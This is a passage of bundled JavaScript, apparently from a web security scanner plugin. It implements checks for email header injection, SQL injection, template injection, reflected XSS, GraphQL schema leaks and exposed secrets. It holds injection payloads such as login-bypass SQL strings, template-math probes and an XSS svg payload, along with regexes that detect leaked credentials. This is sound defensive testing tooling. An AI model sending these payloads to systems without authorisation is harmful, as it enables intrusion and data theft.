        return done({
          findings: [
            {
              name: "Email Header Injection in parameter '" + currentParam.name + "'",
              description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to email/SMTP header injection. ${evidence}

**Payload used:**
\`\`\`
${payload}
\`\`\``,
              severity: Severity.MEDIUM,
              correlation: {
                requestID: request.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
    }
    return advance();
  });
  return {
    metadata: {
      id: "email-header-injection",
      name: "Email Header Injection",
      description: "Detects email/SMTP header injection in mail-related parameters via reflected injected headers or mail error signatures",
      type: "active",
      tags: [Tags.EMAIL, Tags.CRLF, Tags.INJECTION],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0
    }),
    when: (target) => hasParameters(target)
  };
});

// packages/backend/src/checks/excessive-data-exposure/index.ts
var SENSITIVE_FIELDS = [
  "password",
  "passwd",
  "pwd",
  "ssn",
  "social_security",
  "credit_card",
  "card_number",
  "cvv",
  "secret",
  "api_key",
  "apikey",
  "private_key",
  "token",
  "salt",
  "password_hash",
  "hash"
];
function isJson(contentType) {
  if (contentType === void 0) return false;
  return contentType.toLowerCase().includes("json");
}
var excessive_data_exposure_default = defineCheck(({ step }) => {
  step("inspect", (state, context) => {
    const { response } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const contentType = response.getHeader("content-type")?.[0];
    if (!isJson(contentType)) {
      return done({ state });
    }
    const body = response.getBody()?.toText();
    if (body === void 0 || body.length === 0) {
      return done({ state });
    }
    const found = /* @__PURE__ */ new Set();
    for (const field of SENSITIVE_FIELDS) {
      const pattern = new RegExp(
        `"${field}"\\s*:\\s*("(?!"\\s*[,}])[^"]+"|[^,}\\s"][^,}]*)`,
        "i"
      );
      if (pattern.test(body)) {
        found.add(field);
      }
    }
    if (found.size === 0) {
      return done({ state });
    }
    const findings = Array.from(found).map((field) => ({
      name: `Excessive Data Exposure: '${field}' field returned by API`,
      description: `The JSON API response exposes a sensitive field \`${field}\` with a populated value. APIs should not return secrets, credentials, or sensitive PII to clients.

**Field detected:** \`${field}\`

Review whether this field should be serialized in the API response at all; filter it server-side.`,
      severity: Severity.MEDIUM,
      correlation: {
        requestID: context.target.request.getId(),
        locations: []
      }
    }));
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "excessive-data-exposure",
      name: "Excessive Data Exposure",
      description: "Detects sensitive fields (credentials, secrets, PII) returned in JSON API responses",
      type: "passive",
      tags: [
        Tags.PII,
        Tags.SENSITIVE_DATA,
        Tags.API,
        Tags.INFORMATION_DISCLOSURE
      ],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    when: (target) => target.response !== void 0
  };
});

// packages/backend/src/payloads/index.ts
var SQLI_ERROR_SIGNATURES = [
  /You have an error in your SQL syntax/i,
  /warning:\s*mysqli?_/i,
  /MySqlException/i,
  /valid MySQL result/i,
  /com\.mysql\.jdbc/i,
  /MySQLSyntaxErrorException/i,
  /check the manual that corresponds to your (MySQL|MariaDB) server/i,
  /PostgreSQL.{0,20}ERROR/i,
  /pg_query\(\)/i,
  /pg_exec\(\)/i,
  /PSQLException/i,
  /org\.postgresql\.util/i,
  /unterminated quoted string/i,
  /Unclosed quotation mark after the character string/i,
  /Microsoft OLE DB Provider for SQL Server/i,
  /Incorrect syntax near/i,
  /ODBC SQL Server Driver/i,
  /SQLServer JDBC Driver/i,
  /com\.microsoft\.sqlserver\.jdbc/i,
  /ORA-\d{5}/i,
  /Oracle error/i,
  /quoted string not properly terminated/i,
  /SQLITE_ERROR/i,
  /sqlite3\.OperationalError/i,
  /SQLite\/JDBCDriver/i,
  /unrecognized token/i,
  /SQL syntax.*MariaDB/i,
  /DB2 SQL error/i,
  /Sybase message/i
];
var SQLI_BOOLEAN_PAIRS = [
  { trueP: "' AND '1'='1", falseP: "' AND '1'='2" },
  { trueP: '" AND "1"="1', falseP: '" AND "1"="2' },
  { trueP: " AND 1=1", falseP: " AND 1=2" },
  { trueP: "' AND '1'='1'-- -", falseP: "' AND '1'='2'-- -" },
  { trueP: ") AND (1=1", falseP: ") AND (1=2" }
];
var SSTI_MATH = [
  { payload: "{{1337*1331}}", expected: "1779547", engine: "Jinja2/Twig" },
  { payload: "${1337*1331}", expected: "1779547", engine: "FreeMarker/JSP-EL" },
  { payload: "#{1337*1331}", expected: "1779547", engine: "Pug/Ruby" },
  { payload: "<%= 1337*1331 %>", expected: "1779547", engine: "ERB" },
  { payload: "{1337*1331}", expected: "1779547", engine: "Smarty" },
  { payload: "[[${1337*1331}]]", expected: "1779547", engine: "Thymeleaf" },
  { payload: "#set($x=1337*1331)$x", expected: "1779547", engine: "Velocity" },
  { payload: "@(1337*1331)", expected: "1779547", engine: "Razor" },
  { payload: "{{= 1337*1331 }}", expected: "1779547", engine: "EJS/Underscore" },
  { payload: "${{1337*1331}}", expected: "1779547", engine: "Handlebars/generic" }
];

// packages/backend/src/checks/form-link-attack/index.ts
var XSS_MARK = "oaiX9f2";
var SSTI_A = 1337;
var SSTI_B = 1331;
function resolvePath(base, action) {
  if (action === "" || action === "#") return base;
  if (/^(?:[a-z][a-z0-9+.-]*:|\/\/)/i.test(action)) return void 0;
  if (action.startsWith("/")) return action.split("#")[0];
  const dir = base.replace(/\/[^/]*$/, "/");
  return (dir + action).split("#")[0];
}
function crawlPaths(html, basePath) {
  const paths = [];
  const hrefRe = /<a\b[^>]*\bhref\s*=\s*["']([^"']+)["']/gi;
  let match;
  while ((match = hrefRe.exec(html)) !== null) {
    const href = match[1];
    if (!href || href.startsWith("#") || href.startsWith("?")) continue;
    const path = resolvePath(basePath, href)?.split("?")[0];
    if (!path || !path.startsWith("/") || path.startsWith("//")) continue;
    if (/\/(?:logout|signout|delete|remove|destroy|reset|unsubscribe)(?:\/|$)/i.test(path)) continue;
    if (/\.(?:pdf|zip|gz|png|jpe?g|gif|svg|woff2?|css|mp4|mp3)$/i.test(path)) continue;
    paths.push(path);
  }
  return paths;
}
function parseForms(html, basePath) {
  const points = [];
  const formRe = /<form\b[^>]*>([\s\S]*?)<\/form>/gi;
  let m;
  while ((m = formRe.exec(html)) !== null) {
    const tag = m[0];
    const inner = m[1] ?? "";
    const actionMatch = /action\s*=\s*["']([^"']*)["']/i.exec(tag);
    const methodMatch = /method\s*=\s*["']([^"']*)["']/i.exec(tag);
    const action = actionMatch?.[1] ?? "";
    const method = (methodMatch?.[1] ?? "GET").toUpperCase() === "POST" ? "POST" : "GET";
    const path = resolvePath(basePath, action);
    if (path === void 0) continue;
    if (/\/(?:logout|signout|delete|remove|destroy|reset|unsubscribe)(?:\/|$)/i.test(path)) continue;
    const fields = {};
    const types = {};
    const inputRe = /<(?:input|textarea|select)\b[^>]*\bname\s*=\s*["']([^"']+)["'][^>]*>/gi;
    let im;
    while ((im = inputRe.exec(inner)) !== null) {
      const name = im[1];
      if (name === void 0) continue;
      const valMatch = /\bvalue\s*=\s*["']([^"']*)["']/i.exec(im[0]);
      const typeMatch = /\btype\s*=\s*["']([^"']*)["']/i.exec(im[0]);
      const type = (typeMatch?.[1] ?? "").toLowerCase();
      if (type === "submit" || type === "button" || type === "file" || type === "image") continue;
      fields[name] = valMatch?.[1] ?? "test";
      types[name] = type;
    }
    const names = Object.keys(fields);
    if (names.length === 0) continue;
    if (method === "POST") {
      const formTag = tag.slice(0, tag.indexOf(">") + 1);
      const loginHint = /login|signin|sign-in|authenticate|session/i.test(`${path} ${basePath} ${formTag}`);
      if (!loginHint || /signup|register|reset|change-password|forgot/i.test(`${path} ${basePath} ${formTag}`)) continue;
      const password = names.find((name) => types[name] === "password");
      const username = names.find((name) => name !== password && types[name] !== "hidden" && (/user(name)?|login|e.?mail/i.test(name) || types[name] === "text" || types[name] === "email"));
      if (!password || !username) continue;
      for (const target of [username, password]) {
        points.push({ method, path, fields: { ...fields }, target, origin: "login-form", authFields: { username, password } });
      }
      continue;
    }
    for (const target of names) {
      points.push({ method, path, fields: { ...fields }, target, origin: "form" });
    }
  }
  return points;
}
function parseLinks(html, basePath) {
  const points = [];
  const hrefRe = /<a\b[^>]*\bhref\s*=\s*["']([^"']*\?[^"'#]+)["']/gi;
  let m;
  while ((m = hrefRe.exec(html)) !== null) {
    const href = m[1];
    if (href === void 0) continue;
    if (/^https?:\/\//i.test(href)) continue;
    const [rawPath, query] = href.split("?");
    const path = resolvePath(basePath, rawPath ?? "");
    if (path === void 0 || query === void 0) continue;
    const params = new URLSearchParams(query);
    for (const [name] of params.entries()) {
      const fields = {};
      params.forEach((v, k) => fields[k] = v);
      points.push({ method: "GET", path, fields, target: name, origin: "link" });
    }
  }
  return points;
}
function selectPoints(points, limit) {
  const grouped = /* @__PURE__ */ new Map();
  for (const point of points) {
    const key = `${point.method}|${point.path}|${point.target}`;
    const group = grouped.get(key) ?? [];
    const value = point.fields[point.target] ?? "";
    if (!group.some((item) => item.fields[item.target] === value)) group.push(point);
    grouped.set(key, group);
  }
  const selected = [];
  for (const group of grouped.values()) {
    const meaningful = group.find((point) => /[1-9]/.test(point.fields[point.target] ?? ""));
    if (meaningful) selected.push(meaningful);
    const fallback = group.find((point) => point !== meaningful);
    if (fallback) selected.push(fallback);
  }
  return selected.slice(0, limit);
}
function sqlBooleanPairs(base) {
  return /^\d+$/.test(base) ? [SQLI_BOOLEAN_PAIRS[2], SQLI_BOOLEAN_PAIRS[0]] : [SQLI_BOOLEAN_PAIRS[0], SQLI_BOOLEAN_PAIRS[2]];
}
function buildBody(fields) {
  const p = new URLSearchParams();
  for (const [k, v] of Object.entries(fields)) p.set(k, v);
  return p.toString();
}
function limitPoints(aggr, profile) {
  if (profile === "bug-bounty") return 200;
  if (profile === "try-harder") return 120;
  switch (aggr) {
    case ScanAggressivity.LOW:
      return 6;
    case ScanAggressivity.MEDIUM:
      return 20;
    case ScanAggressivity.HIGH:
      return 80;
    default:
      return 6;
  }
}
function crawlLimits(aggr, profile) {
  if (profile === "bug-bounty") return { pages: 40, depth: 4 };
  if (profile === "try-harder") return { pages: 24, depth: 3 };
  if (aggr === ScanAggressivity.HIGH) return { pages: 12, depth: 2 };
  if (aggr === ScanAggressivity.MEDIUM) return { pages: 4, depth: 1 };
  return { pages: 0, depth: 0 };
}
var form_link_attack_default = defineCheck(({ step }) => {
  step("discover", async (state, context) => {
    const response = context.target.response;
    const body = response?.getBody()?.toText();
    const ct = response?.getHeader("Content-Type")?.[0]?.toLowerCase() ?? "";
    if (body === void 0 || !(ct.includes("html") || ct === "")) {
      return done({ state });
    }
    const basePath = context.target.request.getPath();
    const points = [
      ...parseForms(body, basePath),
      ...parseLinks(body, basePath)
    ];
    const { pages, depth } = crawlLimits(context.config.aggressivity, context.config.profile);
    const seen = /* @__PURE__ */ new Set([basePath]);
    const queue = crawlPaths(body, basePath).map((path) => ({ path, depth: 1 }));
    let fetched = 0;
    while (queue.length > 0 && fetched < pages) {
      const next = queue.shift();
      if (!next || next.depth > depth || seen.has(next.path)) continue;
      seen.add(next.path);
      const spec = context.target.request.toSpec();
      spec.setMethod("GET");
      spec.setPath(next.path);
      spec.setQuery("");
      spec.setBody("");
      try {
        const { response: page } = await context.sdk.requests.send(spec);
        fetched += 1;
        const pageType = page?.getHeader("Content-Type")?.[0]?.toLowerCase() ?? "";
        const pageBody = page?.getBody()?.toText();
        if (!pageBody || pageType && !pageType.includes("html")) continue;
        points.push(...parseForms(pageBody, next.path), ...parseLinks(pageBody, next.path));
        if (next.depth < depth) {
          for (const path of crawlPaths(pageBody, next.path)) {
            if (!seen.has(path)) queue.push({ path, depth: next.depth + 1 });
          }
        }
      } catch {
      }
    }
    const uniquePoints = selectPoints(points, limitPoints(context.config.aggressivity, context.config.profile));
    if (uniquePoints.length === 0) return done({ state });
    return continueWith({ nextStep: "attack", state: { points: uniquePoints, index: 0 } });
  });
  step("attack", async (state, context) => {
    if (state.index >= state.points.length) return done({ state });
    const point = state.points[state.index];
    if (point === void 0) return done({ state });
    const next = { ...state, index: state.index + 1 };
    if (point.authFields && !context.config.allowLoginSqlProbes) {
      return continueWith({ nextStep: "attack", state: next });
    }
    const synthetic = `oai-invalid-${Date.now().toString(36)}`;
    const mkSpec = (value) => {
      const spec = context.target.request.toSpec();
      spec.setMethod(point.method);
      const actionUrl = new URL(point.path, "http://scanner.invalid");
      spec.setPath(actionUrl.pathname);
      const fields = { ...point.fields };
      if (point.authFields) {
        fields[point.authFields.username] = synthetic;
        fields[point.authFields.password] = synthetic;
      }
      fields[point.target] = value;
      if (point.method === "GET") {
        const q = new URLSearchParams(actionUrl.search);
        for (const [k, v] of Object.entries(fields)) q.set(k, v);
        spec.setQuery(q.toString());
        spec.setBody("");
      } else {
        spec.setQuery(actionUrl.search.slice(1));
        spec.setBody(buildBody(fields));
        spec.setHeader("Content-Type", "application/x-www-form-urlencoded");
      }
      return spec;
    };
    const base = point.authFields ? synthetic : point.fields[point.target] ?? "test";
    const where = `${point.origin} field '${point.target}' at ${point.method} ${point.path}`;
    if (point.authFields) {
      try {
        const baseline = await context.sdk.requests.send(mkSpec(base));
        const baselineRepeat = await context.sdk.requests.send(mkSpec(base));
        const baseCode = baseline.response?.getCode();
        const baseLocation = baseline.response?.getHeader("Location")?.[0] ?? "";
        const baseBody = baseline.response?.getBody()?.toText() ?? "";
        if (baseCode === void 0 || baseCode !== baselineRepeat.response?.getCode() || baseLocation !== (baselineRepeat.response?.getHeader("Location")?.[0] ?? "")) {
          return continueWith({ nextStep: "attack", state: next });
        }
        const payload = "' OR 1=1 --";
        const injected = await context.sdk.requests.send(mkSpec(payload));
        const injectedBody = injected.response?.getBody()?.toText() ?? "";
        const injectedLocation = injected.response?.getHeader("Location")?.[0] ?? "";
        const signature = SQLI_ERROR_SIGNATURES.find((re) => re.test(injectedBody) && !re.test(baseBody));
        const changedRedirect = injected.response?.getCode() === 302 && injectedLocation !== "" && injectedLocation !== baseLocation && !/login|signin|authenticate/i.test(injectedLocation);
        if (signature || changedRedirect) {
          const repeat = await context.sdk.requests.send(mkSpec(payload));
          const repeatedBody = repeat.response?.getBody()?.toText() ?? "";
          const confirmed = signature ? signature.test(repeatedBody) : repeat.response?.getCode() === 302 && repeat.response?.getHeader("Location")?.[0] === injectedLocation;
          if (confirmed) {
            return continueWith({
              nextStep: "attack",
              state: next,
              findings: [{
                name: `Potential login SQLi in field '${point.target}'`,
                description: `A synthetic invalid login was compared twice against payload \`${payload}\` in ${where}. ${signature ? "A database error appeared only with the payload." : `The payload changed the redirect from \`${baseLocation || "none"}\` to \`${injectedLocation}\`.`} The result repeated. Authentication as another identity and SQL query control remain unverified.`,
                severity: Severity.HIGH,
                correlation: { requestID: injected.request.getId(), locations: [] }
              }]
            });
          }
        }
      } catch {
      }
      return continueWith({ nextStep: "attack", state: next });
    }
    try {
      const baselineBody = (await context.sdk.requests.send(mkSpec(base))).response?.getBody()?.toText() ?? "";
      const { request: r1, response: resp1 } = await context.sdk.requests.send(mkSpec(base + "'"));
      const b1 = resp1?.getBody()?.toText() ?? "";
      const sig = SQLI_ERROR_SIGNATURES.find((re) => re.test(b1) && !re.test(baselineBody));
      if (sig !== void 0) {
        return continueWith({
          nextStep: "attack",
          state: next,
          findings: [{
            name: `SQL Injection (error-based) in ${point.origin} field '${point.target}'`,
            description: `A single quote injected into ${where} produced a database error, confirming SQL injection.

**Matched signature:** \`${sig.source}\``,
            severity: Severity.CRITICAL,
            correlation: { requestID: r1.getId(), locations: [] }
          }]
        });
      }
      const sstiPayload = `${base}${SSTI_MATH[0]?.payload ?? "{{1337*1331}}"}`;
      const { request: r2, response: resp2 } = await context.sdk.requests.send(mkSpec(sstiPayload));
      const b2 = resp2?.getBody()?.toText() ?? "";
      const product = String(SSTI_A * SSTI_B);
      if (b2.includes(product) && !b2.includes("1337*1331")) {
        return continueWith({
          nextStep: "attack",
          state: next,
          findings: [{
            name: `Server-Side Template Injection in ${point.origin} field '${point.target}'`,
            description: `Template expression evaluated to \`${product}\` in ${where}, confirming SSTI (often RCE-capable).`,
            severity: Severity.CRITICAL,
            correlation: { requestID: r2.getId(), locations: [] }
          }]
        });
      }
      const xssPayload = `"><svg/onload=alert(${XSS_MARK})>`;
      const { request: r3, response: resp3 } = await context.sdk.requests.send(mkSpec(xssPayload));
      const b3 = resp3?.getBody()?.toText() ?? "";
      if (b3.includes(xssPayload) && !baselineBody.includes(xssPayload) && (await context.sdk.requests.send(mkSpec(xssPayload))).response?.getBody()?.toText()?.includes(xssPayload)) {
        return continueWith({
          nextStep: "attack",
          state: next,
          findings: [{
            name: `Potential reflected XSS in ${point.origin} field '${point.target}'`,
            description: `Payload \`${xssPayload}\` was reflected unencoded twice in ${where}. Browser execution and impact require validation.`,
            severity: Severity.HIGH,
            correlation: { requestID: r3.getId(), locations: [] }
          }]
        });
      }
      if (context.config.aggressivity !== ScanAggressivity.LOW) {
        const pairs = sqlBooleanPairs(base);
        const baselineRepeat = await context.sdk.requests.send(mkSpec(base));
        const repeatBody = baselineRepeat.response?.getBody()?.toText() ?? "";
        const close = (a, b) => Math.abs(a - b) / Math.max(b, 1) <= 0.05;
        const stable = baselineBody.length > 0 && close(baselineBody.length, repeatBody.length);
        for (const pair of pairs) {
          if (!pair || !stable) break;
          const sendTrue = await context.sdk.requests.send(mkSpec(base + pair.trueP));
          const sendFalse = await context.sdk.requests.send(mkSpec(base + pair.falseP));
          const trueResp = sendTrue.response?.getBody()?.toText() ?? "";
          const falseResp = sendFalse?.response?.getBody()?.toText() ?? "";
          const diverges = (a, b) => Math.abs(a - b) / Math.max(b, 1) > 0.1;
          if (close(trueResp.length, baselineBody.length) && diverges(falseResp.length, baselineBody.length) && sendTrue.response?.getCode() === baselineRepeat.response?.getCode() && sendFalse.response?.getCode() === baselineRepeat.response?.getCode()) {
            const trueRepeat = await context.sdk.requests.send(mkSpec(base + pair.trueP));
            const falseRepeat = await context.sdk.requests.send(mkSpec(base + pair.falseP));
            const trueRepeatBody = trueRepeat.response?.getBody()?.toText() ?? "";
            const falseRepeatBody = falseRepeat.response?.getBody()?.toText() ?? "";
            if (!close(trueRepeatBody.length, baselineBody.length) || !diverges(falseRepeatBody.length, baselineBody.length) || !close(trueResp.length, trueRepeatBody.length) || !close(falseResp.length, falseRepeatBody.length) || trueRepeat.response?.getCode() !== baselineRepeat.response?.getCode() || falseRepeat.response?.getCode() !== baselineRepeat.response?.getCode()) continue;
            return continueWith({
              nextStep: "attack",
              state: next,
              findings: [{
                name: `Potential SQL Injection (boolean differential) in ${point.origin} field '${point.target}'`,
                description: `Two reproducible TRUE/FALSE comparisons in ${where} showed a boolean differential. SQL query control and impact still require manual validation.

- baseline: ${baselineBody.length}/${repeatBody.length} bytes
- TRUE (${pair.trueP}): ${trueResp.length}/${trueRepeatBody.length} bytes
- FALSE (${pair.falseP}): ${falseResp.length}/${falseRepeatBody.length} bytes`,
                severity: Severity.HIGH,
                correlation: { requestID: sendFalse.request.getId(), locations: [] }
              }]
            });
          }
        }
      }
    } catch {
    }
    return continueWith({ nextStep: "attack", state: next });
  });
  return {
    metadata: {
      id: "form-link-attack",
      name: "Form & Link Insertion-Point Attack (crawl)",
      description: "Crawls same-host HTML links up to two levels (bounded by aggressivity), then tests discovered form and link parameters for SQLi, SSTI and reflected XSS signals",
      type: "active",
      tags: [Tags.INJECTION, Tags.SQLI, Tags.XSS, Tags.SSTI, Tags.ATTACK_SURFACE],
      severities: [Severity.CRITICAL, Severity.HIGH],
      aggressivity: { minRequests: 0, maxRequests: "Infinity" }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({ points: [], index: 0 })
  };
});

// packages/backend/src/checks/graphql-field-suggestion/index.ts
var PROBE_QUERIES = [
  '{"query":"{ __typ }"}',
  '{"query":"{ userr }"}'
];
function isGraphqlTarget(request) {
  if (request.getPath().toLowerCase().includes("graphql")) return true;
  const body = request.getBody()?.toText();
  return body !== void 0 && body.includes('"query"');
}
var graphql_field_suggestion_default = defineCheck(({ step }) => {
  step("prepare", (state, context) => {
    if (!isGraphqlTarget(context.target.request)) {
      return done({ state });
    }
    return continueWith({
      nextStep: "probe",
      state: { probes: [...PROBE_QUERIES] }
    });
  });
  step("probe", async (state, context) => {
    if (state.probes.length === 0) {
      return done({ state });
    }
    const [current, ...remaining] = state.probes;
    if (current === void 0) {
      return done({ state });
    }
    try {
      const spec = context.target.request.toSpec();
      spec.setMethod("POST");
      spec.setHeader("Content-Type", "application/json");
      spec.setBody(current);
      const { request: testRequest, response: testResponse } = await context.sdk.requests.send(spec);
      if (testResponse !== void 0) {
        const body = testResponse.getBody()?.toText() ?? "";
        if (body.includes("Did you mean")) {
          return done({
            findings: [
              {
                name: "GraphQL Field Suggestions Enabled",
                description: `The GraphQL endpoint responded to an invalid field with a \`"Did you mean"\` suggestion.

**Probe:** \`${current}\`

Field suggestions let an attacker reconstruct the schema field-by-field even when introspection is disabled. Disable suggestions in production.`,
                severity: Severity.LOW,
                correlation: {
                  requestID: testRequest.getId(),
                  locations: []
                }
              }
            ],
            state: { ...state, probes: remaining }
          });
        }
        if (body.includes('"errors"') && body.includes("Cannot query field")) {
          return done({
            findings: [
              {
                name: "GraphQL Verbose Schema Errors",
                description: `The GraphQL endpoint returned a verbose \`Cannot query field\` error that can reveal valid field names and schema structure.

**Probe:** \`${current}\`

Return generic errors in production to avoid aiding schema discovery.`,
                severity: Severity.LOW,
                correlation: {
                  requestID: testRequest.getId(),
                  locations: []
                }
              }
            ],
            state: { ...state, probes: remaining }
          });
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "probe",
      state: { ...state, probes: remaining }
    });
  });
  return {
    metadata: {
      id: "graphql-field-suggestion",
      name: "GraphQL Field Suggestion Leak",
      description: "Detects GraphQL field suggestions and verbose errors that enable schema discovery despite disabled introspection",
      type: "active",
      tags: [Tags.GRAPHQL, Tags.API, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.LOW],
      aggressivity: {
        minRequests: 1,
        maxRequests: 2
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({ probes: [] })
  };
});

// packages/backend/src/checks/mixed-content/index.ts
var MIXED_CONTENT_REGEX = /(?:src|href)\s*=\s*["']http:\/\/[^"']+/gi;
var mixed_content_default = defineCheck(({ step }) => {
  step("checkMixedContent", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const isHttps = new URL(request.getUrl()).protocol === "https:";
    if (!isHttps) {
      return done({ state });
    }
    const contentType = response.getHeader("content-type")?.[0]?.toLowerCase();
    if (contentType === void 0 || !contentType.includes("text/html")) {
      return done({ state });
    }
    const body = response.getBody()?.toText();
    if (body === void 0) {
      return done({ state });
    }
    const matches = body.match(MIXED_CONTENT_REGEX);
    if (matches === null || matches.length === 0) {
      return done({ state });
    }
    const unique = [...new Set(matches)].slice(0, 10);
    return done({
      findings: [
        {
          name: "Mixed Content Over HTTPS",
          description: `This page is served over HTTPS but references ${matches.length} resource(s) over insecure \`http://\`. Mixed content can be intercepted or modified by a network attacker and may be blocked by browsers.

**Sample references:**
\`\`\`
${unique.join("\n")}
\`\`\``,
          severity: Severity.MEDIUM,
          correlation: { requestID: request.getId(), locations: [] }
        }
      ],
      state
    });
  });
  return {
    metadata: {
      id: "mixed-content",
      name: "Mixed Content",
      description: "Detects HTTPS pages that load scripts, styles, images, or frames over insecure HTTP",
      type: "passive",
      tags: [Tags.MIXED_CONTENT],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: (target) => target.response !== void 0
  };
});

// packages/backend/src/checks/secrets-disclosure/index.ts
function literalCodeBlock2(value) {
  const longestRun = Math.max(2, ...[...value.matchAll(/`+/g)].map((match) => match[0].length));
  const fence = "`".repeat(longestRun + 1);
  return `${fence}
${value}
${fence}`;
}
var SECRET_PATTERNS = [
  { name: "AWS Access Key", regex: /AKIA[0-9A-Z]{16}/, severity: Severity.HIGH },
  {
    name: "AWS Secret Key",
    regex: /aws_secret_access_key\s*[=:]\s*['"]?[A-Za-z0-9/+]{40}/i,
    severity: Severity.HIGH
  },
  {
    name: "Google API Key",
    regex: /AIza[0-9A-Za-z_\-]{35}/,
    severity: Severity.HIGH
  },
  {
    name: "GCP Service Account",
    regex: /"type"\s*:\s*"service_account"/,
    severity: Severity.HIGH
  },
  {
    name: "GitHub Token",
    regex: /\bgh[pousr]_[0-9A-Za-z]{36,}/,
    severity: Severity.HIGH
  },
  {
    name: "GitLab Personal Access Token",
    regex: /glpat-[0-9A-Za-z_\-]{20}/,
    severity: Severity.HIGH
  },
  {
    name: "Slack Token",
    regex: /xox[baprs]-[0-9A-Za-z\-]{10,}/,
    severity: Severity.HIGH
  },
  {
    name: "Stripe Live Key",
    regex: /(?:sk|rk)_live_[0-9A-Za-z]{24,}/,
    severity: Severity.CRITICAL
  },
  {
    name: "Private Key",
    regex: /-----BEGIN (?:RSA |EC |DSA |OPENSSH |PGP )?PRIVATE KEY-----/,
    severity: Severity.CRITICAL
  },
  {
    name: "JSON Web Token (JWT)",
    regex: /eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+/,
    severity: Severity.MEDIUM
  },
  {
    name: "Generic API Key / Secret Assignment",
    regex: /(?:api[_-]?key|secret|passwd|password|token)['"]?\s*[:=]\s*['"][0-9A-Za-z_\-]{16,}['"]/i,
    severity: Severity.MEDIUM
  },
  {
    name: "Firebase Database URL",
    regex: /[a-z0-9.-]+\.firebaseio\.com/,
    severity: Severity.LOW
  },
  {
    name: "Basic Auth Credentials in URL",
    regex: /https?:\/\/[^/\s:@]+:[^/\s:@]+@/,
    severity: Severity.HIGH
  }
];
var secrets_disclosure_default = defineCheck(({ step }) => {
  step("scanBody", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const body = response.getBody()?.toText();
    if (body === void 0 || body.length === 0) {
      return done({ state });
    }
    const findings = [];
    const seenTypes = /* @__PURE__ */ new Set();
    for (const pattern of SECRET_PATTERNS) {
      if (seenTypes.has(pattern.name)) {
        continue;
      }
      const match = pattern.regex.exec(body);
      if (match !== null) {
        seenTypes.add(pattern.name);
        findings.push({
          name: `Secret Disclosure: ${pattern.name}`,
          description: `A potential **${pattern.name}** was detected in the response body. Secrets exposed in responses can be harvested by anyone able to observe the traffic and may grant unauthorized access to systems or data.

**Type:** ${pattern.name}
**Match:**
${literalCodeBlock2(match[0])}

Review the correlated response in Caido and rotate the credential if it is valid.`,
          severity: pattern.severity,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "secrets-disclosure",
      name: "Secret / API Key Disclosure",
      description: "Detects secrets, API keys, tokens, and private keys leaked in HTTP response bodies",
      type: "passive",
      tags: [Tags.SECRET, Tags.SENSITIVE_DATA, Tags.INFORMATION_DISCLOSURE],
      severities: [
        Severity.CRITICAL,
        Severity.HIGH,
        Severity.MEDIUM,
        Severity.LOW
      ],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/sensitive-data-in-url/index.ts
var SENSITIVE_NAMES = [
  "token",
  "access_token",
  "refresh_token",
  "api_key",
  "apikey",
  "secret",
  "password",
  "passwd",
  "pwd",
  "session",
  "sessionid",
  "sid",
  "auth",
  "jwt",
  "key",
  "credential"
];
var JWT_REGEX = /^eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*$/;
var LONG_SECRET_REGEX = /^[A-Za-z0-9+/_-]{32,}={0,2}$/;
var sensitive_data_in_url_default = defineCheck(({ step }) => {
  step("checkUrl", (state, context) => {
    const { request } = context.target;
    const query = request.getQuery();
    if (query === void 0 || query === "") {
      return done({ state });
    }
    const pairs = [];
    try {
      new URLSearchParams(query).forEach((value, name) => {
        pairs.push([name, value]);
      });
    } catch {
      return done({ state });
    }
    const findings = [];
    const flagged = /* @__PURE__ */ new Set();
    for (const [name, value] of pairs) {
      if (flagged.has(name)) continue;
      const nameLower = name.toLowerCase();
      const nameMatch = SENSITIVE_NAMES.some(
        (candidate) => nameLower.includes(candidate)
      );
      const valueMatch = JWT_REGEX.test(value) || LONG_SECRET_REGEX.test(value);
      if (nameMatch || valueMatch) {
        flagged.add(name);
        const reason = nameMatch ? `the parameter name \`${name}\` suggests sensitive content` : `the parameter \`${name}\` carries a token-like value`;
        findings.push({
          name: `Sensitive Data in URL parameter '${name}'`,
          description: `The request transmits sensitive data in the URL query string (${reason}). Values in the query string are commonly logged by servers, proxies, and browser history, and leak via the \`Referer\` header to third parties.

**Remediation:** Transmit secrets in the request body or an \`Authorization\` header, never in the URL.`,
          severity: Severity.MEDIUM,
          correlation: { requestID: request.getId(), locations: [] }
        });
      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "sensitive-data-in-url",
      name: "Sensitive Data in URL",
      description: "Detects tokens, credentials, and session identifiers passed in the URL query string where they can leak via logs and the Referer header",
      type: "passive",
      tags: [Tags.SENSITIVE_DATA, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
